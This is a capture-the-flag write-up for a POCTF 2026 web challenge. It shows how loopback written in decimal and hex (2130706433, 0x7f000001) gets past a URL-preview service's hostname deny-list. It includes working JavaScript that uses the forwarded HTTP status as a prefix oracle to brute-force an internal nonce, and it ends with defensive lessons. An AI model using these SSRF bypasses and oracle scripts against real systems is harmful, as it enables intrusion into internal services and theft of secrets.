---
event: POCTF 2026
category: Web
wave: 4
points: 137
status: solved
date: 2026-11-23
tags:
  - ctf/poctf
---

# The Logic Inside

> [!info] Challenge
> **POCTF 2026** · Web · Wave 4 · 137 pts
> Bittner & Cross, LLP run an internal URL preview service: it fetches a user-supplied URL but never returns the body, only the request outcome and the upstream HTTP status. A hostname filter blocks loopback and private addresses. A second app is bound to `127.0.0.1:9001`, unreachable from outside; its `/flag?guess=<hex>` returns **200** if the guess is a prefix of your team's 16-char hex nonce, **404** otherwise. Reach it through the preview service and recover the full nonce.

*Challenge page*

![Challenge page|700](W4-the%20logic%20inside_1.png)

<br>

*URL preview service*

![URL preview service|700](W4-the%20logic%20inside_2.png)

> [!quote] Given
> - Preview API: `POST /challenges/the-logic-inside/_app/api/preview` with JSON `{ "url": "..." }`.
> - It returns `{ ok, upstream_status, ... }` on success, or `{ ok:false, error:"host blocked by policy", hostname_seen }` when the filter trips.
> - Internal oracle: `127.0.0.1:9001/flag?guess=<hex>` → 200 if prefix-match, 404 if not.

---

## 1 · Bypass the hostname filter (SSRF)

Direct loopback is blocked, and the error even echoes what it saw:

```json
POST {"url":"http://127.0.0.1:9001/"}   -> { "error":"host blocked by policy", "hostname_seen":"127.0.0.1" }
// same for localhost and 0.0.0.0
```

The filter matches on the **textual hostname**, not on what the address resolves to. Loopback has many spellings, and the integer and hex forms sail straight past the deny-list:

| URL | Result |
|---|---|
| `http://127.0.0.1:9001/` | 403 blocked (`hostname_seen: 127.0.0.1`) |
| `http://localhost:9001/` | 403 blocked |
| `http://127.0.0.1.nip.io:9001/` | 403 (string still contains `127.0.0.1`) |
| `http://[::1]:9001/` | ConnectionError (app binds IPv4 only) |
| **`http://2130706433:9001/`** | **ok — reaches 127.0.0.1** (decimal IP) |
| **`http://0x7f000001:9001/`** | **ok — reaches 127.0.0.1** (hex IP) |

`2130706433` is just `127.0.0.1` written as a 32-bit integer; the HTTP client resolves it to loopback, but the filter never recognised it.

---

## 2 · Turn the status code into an oracle

The body is never returned, but the preview service reports `upstream_status`, and that is the whole game. `/flag?guess=<hex>` answers 200 for a correct prefix and 404 otherwise (empty guess returns 400). So the status code alone leaks whether each guess is on the right track. Recover the nonce one hex digit at a time: at each position, try `prefix + 0..f`, keep the digit that returns 200, move on. At most 16 x 16 = 256 requests.

```js
// Browser console on the preview-service page (same-origin, uses your session).
const API = '/challenges/the-logic-inside/_app/api/preview';
const hex = '0123456789abcdef';
// decimal 2130706433 == 127.0.0.1, bypasses the hostname deny-list
const status = async (guess) => {
  const r = await fetch(API, {
    method: 'POST', headers: { 'Content-Type': 'application/json' },
    body: JSON.stringify({ url: `http://2130706433:9001/flag?guess=${guess}` }),
  });
  return (await r.json()).upstream_status;     // 200 = prefix match, 404 = no
};

let nonce = '';
for (let i = 0; i < 16; i++) {
  for (const c of hex) {
    if (await status(nonce + c) === 200) { nonce += c; break; }
  }
}
console.log('nonce =', nonce);                 // 70c939064c57b880
```

> [!success] Recovered
> ```
> 7 → 70 → 70c → 70c9 → … → 70c939064c57b880
> guess = 70c939064c57b880  →  upstream_status 200  (full match)
> ```

Submit the raw 16-char nonce on the challenge platform.

---

## 🚩 Flag

> [!check] Solved
> nonce: `70c939064c57b880`

---

## 💡 Lessons

> [!tip]- Click to expand
> - **SSRF deny-list bypass.** A filter that blocks the strings `127.0.0.1` / `localhost` is trivially evaded: `2130706433` (decimal), `0x7f000001` (hex), `0177.0.0.1` (octal), and similar all resolve to loopback without spelling it out. Block on the *resolved* IP and its range, after resolution, not on the hostname text, and prefer an allow-list of permitted destinations.
> - **A status code is data.** Hiding the response body is not enough. A service that forwards the upstream status still leaks a boolean, and a boolean is all you need to exfiltrate a secret against a prefix-checking endpoint. The `/flag?guess=` design hands out one bit per request.
> - **Prefix matching leaks secrets.** Comparing a guess against the start of a secret turns a 16^16 search into a linear 16x16 walk. Secret comparisons must be all-or-nothing and constant-time, never "matches the beginning of".
> - Recon that paid off: enumerate loopback encodings systematically and watch which representation flips the error from "host blocked" to a real `upstream_status`.
> - Related: [[W1-The Shape of Query]], [[W2-Poisoned Well]], [[W3-No Structure Required]], [[W5-The Apparatus, Levitation]]
